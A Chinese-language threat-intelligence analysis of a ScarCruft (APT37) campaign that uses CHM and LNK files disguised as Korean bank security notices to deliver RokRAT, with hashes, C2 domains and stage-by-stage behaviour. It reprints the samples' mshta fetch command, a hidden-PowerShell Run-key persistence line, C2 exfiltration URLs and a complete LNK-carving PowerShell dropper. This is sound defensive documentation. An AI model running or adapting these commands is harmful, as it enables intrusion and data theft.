# [APT] ScarCruft投递伪装韩国金融机构安全通知的编译帮助文档诱导双击阅读窗口植入RokRAT案

* **攻击类型**：APT 鱼叉钓鱼（恶意 CHM 编译帮助文档与大型 LNK 双轨投递 · 仿冒韩国金融机构安全通知邮件及 Kakao Bank 登录界面掩护 · `mshta`/PowerShell/云端网盘 C2 远控植入）
* **活跃时间与地区**：2022 年 7 月至 2023 年 4 月持续演化；2023 年 3 月 2 日 AhnLab ASEC 披露 `RedEyes (ScarCruft)` 韩国金融安全邮件伪装 CHM 样本（检测规则时间 `2023.03.03.03`），2023 年 5 月 1 日 Check Point Research 发布涵盖同期伪装金融安全邮件诱饵与 `ROKRAT` 感染链的综合报告 · 韩国本土政企、金融机构用户、涉朝研究及外交/行政机构人员
* **涉事软件与样本**：
  * 威胁行为体：`ScarCruft`（又名 `RedEyes`、`APT37`、`Inky Squid`、`Reaper`）
  * 恶意载体与家族：
    * CHM 编译帮助文件样本（AhnLab ASEC，判定为 `Trojan/CHM.Agent`）：MD5 `8d2eebd10d90953cfada64575328ae24`，复用 2023 年 2 月 `M2RAT` 同源持久化命令格式
    * 同期 `securityMail` 金融安全邮件诱饵 LNK 链（Check Point Research）：`securityMail (1).zip`（SHA-256 `eb03f8b8e41b3ad27ccdecb092111e2c3c010436ad59add42755e2af04762b67`）、`securityMail_1031.html.lnk`（SHA-256 `050c65d45e5f21018aa940f0188c4aa1318ac3df865d901f8643ed7ce4a4b52c`）、`securityMail_1101.html.lnk`（SHA-256 `5a3f1d14b9cc4890db64fbc41818d7039f25b0120574dcdec4e20d13e6b2740c`）、`27868.bat`（SHA-256 `c4029a2f1d0c07ae2b388b5a4076fba41e57af0dd0d2d0f86844464f22d63861`）、`11702.zip` / `17399.zip`（SHA-256 `9a4c61cdf0e291dc364c568aa161f744f59065efeafc72a3f892e12cbf88fc5b`）、`mfc100.dll`（经 Themida 加壳的 `Amadey` 载荷，SHA-256 `0e926d8b6fbf6f14a2a19d4d4af843253f9f5f6de337956a12dde279f3321d78`）
    * 平行 LNK/DOC 投放之核心远控 `ROKRAT`（又名 `DOGCALL`）相关样本：`projects in Libya.zip`（`00d88009fa50bfab849593291cce20f8b2f2e2cf2428d9728e06c69fced55ed5`）、`Pipelines Profile (Elfeel- Sharara-Mellitah + Wafa – Mellitah).lnk`（`6753933cd54e4eba497c48d63c7418a8946b4b6c44170105d489d29f1fe11494`）、`사례비_지급의뢰서.doc`（`12ecabf01508c40cfea1ebc3958214751acfb1cd79a5bf2a4b42ebf172d7381b`）、`북 외교관 선발파견 및 해외공관.lnk`（`479894be4c5dec0992ad3c5b21fb1423643996d80d59dcca76386bb325dc811e`）、`북한외교정책결정과정.lnk`（`c5c05f9df89fc803884fed2bd20a3824eae95eeb34a1827bf5210e4ac17beadd`）
  * C2 与外部通信设施：
    * CHM 链远端脚本与 C2：`hxxp://shacc[.]kr/skin/product/1.html`、`hxxp://shacc[.]kr/skin/product/mid.php?U=[Computer name]+[Username]`、`hxxp://shacc[.]kr/skin/product/mid.php?R=[BASE64-encoded]`
    * `ROKRAT` 云端 C2 通道：`pCloud`（主用）、`Yandex Cloud`（备用）、`Dropbox` 与 `OneDrive`（`api.onedrive.com/v1.0/shares/...`）；仿冒下载站包括 `link[.]b4a[.]app`、`docx1[.]b4a[.]app`、`naver-file[.]com`、`nate-download[.]com`、`daum-store[.]com`、`naver-storage[.]com`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：定向投递伪装韩国金融机构安全邮件主题的诱饵附件

* **行为序列与强迫交互**：
  1. 针对韩国本土政企及特定目标用户，ScarCruft 制作与目标关切高度相关的钓鱼邮件或压缩包附件（包括伪装成韩国金融公司安全通知邮件的 `.chm` 编译帮助文档，以及同期的 `securityMail.zip` 压缩包、`사례비_지급의뢰서.doc` 等）。
  2. 在 AhnLab ASEC 披露的 2023 年 3 月事件中，攻击者直接分发 `.chm` 编译帮助文件，引导收到“金融安全邮件”的目标用户在 Windows 终端双击查阅内容。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * AhnLab ASEC 报告指出，当该 CHM 文件被执行时，界面会显示一个伪装成来自韩国某金融公司安全通知邮件的帮助阅读窗口（a Help screen disguised as a security email from a Korean financial company）。
> * 2022 年 11 月同期发现的 `securityMail.zip` 内含 `securityMail_1031.html.lnk` 与 `securityMail_1101.html.lnk`，释放打开仿冒韩国 Kakao Bank 登录界面的 `securityMail_1031.html` 诱饵页以转移受害者注意力。

#### 阶段 2：双击弹出安全公告帮助窗口掩护内嵌脚本自动触发

* **行为序列与强迫交互**：
  1. 用户双击打开 `.chm` 文件后，Windows 帮助查看器（`hh.exe`）在前台渲染出伪装成韩国金融机构安全邮件的中文/韩文公告排版画面，借正常文档阅读体验消除受害者疑虑。
  2. 与此同时，CHM 内部 HTML 嵌有的恶意 `ShortCut` 对象通过 `Click` 方法被自动触发，在用户毫无察觉的情况下静默执行 `Item1` 项指定的命令，派生系统进程 `mshta.exe` 访问远程恶意页面 `hxxp://shacc[.]kr/skin/product/1.html`。
  3. 而在 Check Point 追踪的平行 `LNK` 投递分支中（`securityMail`、`Projects in Libya`、`North Korea Diplomacy` 等），双击伪装 `.lnk` 后同样在前台先释放并打开 HTML（仿冒 Kakao Bank）、PDF 或 HWP 诱饵文件，同步在后台写入并运行批处理脚本。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段帮助阅读窗口内部的具体逐字韩文文本（仅说明其呈现为伪装韩国金融公司的安全邮件页面及 Kakao Bank 登录页）。

#### 阶段 3：远程 HTA/JS 解码加载加密 PowerShell 与持久化驻留

* **行为序列与强迫交互**：
  1. 在 CHM 链中，`mshta.exe` 获取并执行的 `1.html` 内含 JavaScript 代码，负责解码并运行经过编码的 PowerShell 命令。
  2. 该 PowerShell 命令与 RedEyes（ScarCruft）2023 年 2 月 `M2RAT` 攻击第 2.3 阶段高度同源：首先在用户级自启动注册表项 `HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run` 下写入键值 `icxrNpVd`，利用 `ping -n 1 -w 361881 2.2.2.2 || mshta hxxp://shacc[.]kr/skin/product/1.html` 实现延迟重连型持久化。
  3. 在 Check Point 追踪的平行 `ROKRAT` LNK 链中，PowerShell 脚本通过 OneDrive 下载经首字节异或加密的载荷，利用 `GlobalAlloc`/`VirtualProtect`/`CreateThread` 将 Shellcode 注入 `powershell.exe` 内存后以四字节 XOR 密钥释放执行 `ROKRAT`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：C2 双向指令轮询、文件窃取与系统劫持

* **行为序列与强迫交互**：
  1. CHM 链中的 PowerShell 后门向 `hxxp://shacc[.]kr/skin/product/mid.php?U=[Computer name]+[Username]` 发起 GET 请求登记主机标识并拉取攻击者下发的控制指令，随后将命令执行结果经 Base64 编码后通过 `hxxp://shacc[.]kr/skin/product/mid.php?R=[BASE64-encoded]` 回传，支持任意文件下载与敏感信息窃取。
  2. 在 `ROKRAT` 分支中，木马在内存完成机器指纹采集（含 `IsDebuggerPresent`、`360Tray.exe` 检测、VMware 与 BIOS 注册表查询及屏幕截图 `%TEMP%\<16 hex digits>.tmp`）后，使用四字节 XOR（魔数 `0xBAADFEDE`）、AES-CBC 与硬编码 RSA 公钥三层加密，并将回传数据伪装为 MP3 音频上传至 `pCloud` / `Yandex Cloud` / `Dropbox` 等合法云盘 C2 文件夹，按单字符指令执行文档/音频窃密、任意命令执行及自清理。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **CHM 感染链执行命令、持久化注册表与 C2 通信路径（AhnLab ASEC）**：
  * CHM `ShortCut` 对象 `Click()` 调用 `Item1` 执行命令：
    ```text
    mshta.exe hxxp://shacc[.]kr/skin/product/1.html
    ```
  * 解码后 PowerShell 写入的 `RUN` 自启动注册表项：
    ```text
    Registry path: HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
    Value name: icxrNpVd
    Value: c:\windows\system32\cmd.exe /c PowerShell.exe -WindowStyle hidden -NoLogo -NonInteractive -ep bypass ping -n 1 -w 361881 2.2.2.2 || mshta hxxp://shacc[.]kr/skin/product/1.html
    ```
  * 远控 C2 轮询与结果回传接口：
    ```text
    hxxp://shacc[.]kr/skin/product/mid.php?U=[Computer name]+[Username]   // 接收攻击者指令
    hxxp://shacc[.]kr/skin/product/mid.php?R=[BASE64-encoded]            // 回传命令执行结果
    ```
* **平行分支 LNK（`securityMail_1031.html.lnk`）与 `ROKRAT` 反射注入特征（Check Point Research）**：
  * `securityMail` 链从 LNK 剥离伪装 Kakao Bank HTML 并通过 `rundll32.exe` 拉起 `mfc100.dll`：
    ```powershell
    $dirPath = Get-Location;$lnkpath = Get-ChildItem -Path $dirPath -Recurse *.lnk | where-object {$_.length -eq 0x0000472484} | Select-Object -ExpandProperty FullName;if($lnkpath.length -eq 0) {$dirPath = "$env:temp";$lnkpath = Get-ChildItem -Path $dirPath -Recurse *.lnk | where-object {$_.length -eq 0x0000472484} | Select-Object -ExpandProperty FullName;};$pdfFile = gc $lnkpath -Encoding Byte -TotalCount 00090300 -ReadCount 00090300;$pdfPath = "$env:temp\securityMail_1031.html"; sc $pdfPath ([byte[]]($pdfFile | select -Skip 004386)) -Encoding Byte; & $pdfPath;$exeFile = gc $lnkpath -Encoding Byte -TotalCount 04662404 -ReadCount 04662404;$exePath="$env:public\11702.zip";sc $exePath ([byte[]]($exeFile | select -Skip 00090300)) -Encoding Byte;$shell = new-object -com shell.application;$zip = $shell.Namespace($exePath);if($zip.items().count -gt 0){$executemodule = $env:public + '\' + $zip.items().item(0).name;$shell.Namespace($env:public).CopyHere($zip.items().item(0), 1044) | out-null; remove-item -path $exePath -force;$batPath="$env:public\27868.bat";$cmdline="rundll32.exe `"$executemodule`",Run`r`ndel /f /q %0";sc $batPath $cmdline;start-process -filepath $batPath -windowstyle hidden;}
    ```
  * `ROKRAT` 云端 C2 协议与反分析要点：
    * 配置中以数字标识云盘：`1` 本地测试、`3` Dropbox、`4` pCloud、`5` Yandex Cloud；主备双 C2 切换。
    * 通过 `GetTickCount` 与 `rand`（执行时间为种子）生成文件名，上传内容固定包含 `0xBAADFEDE` 头部用于反向还原 4 字节 XOR 密钥，随后叠加 AES-CBC 与硬编码 RSA 公钥加密。
    * 内置进程名 DJB2 变体哈希（初始值 `5381`，乘子 `33`）用于识别并终止 Hancom Office 残留进程 `gbb.exe`/`gswin32c.exe`，以及检测 `360Tray.exe` 动态调整 Shellcode 超时阈值（24 秒 → 48 秒）。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [ScarCruft Distributing RokRAT Malware Disguised as Financial Security Mail (CHM) - AhnLab ASEC](https://asec.ahnlab.com/en/49089)
  * [Chain Reaction: RokRAT's Missing Link - Check Point Research](https://research.checkpoint.com/2023/chain-reaction-rokrats-missing-link)
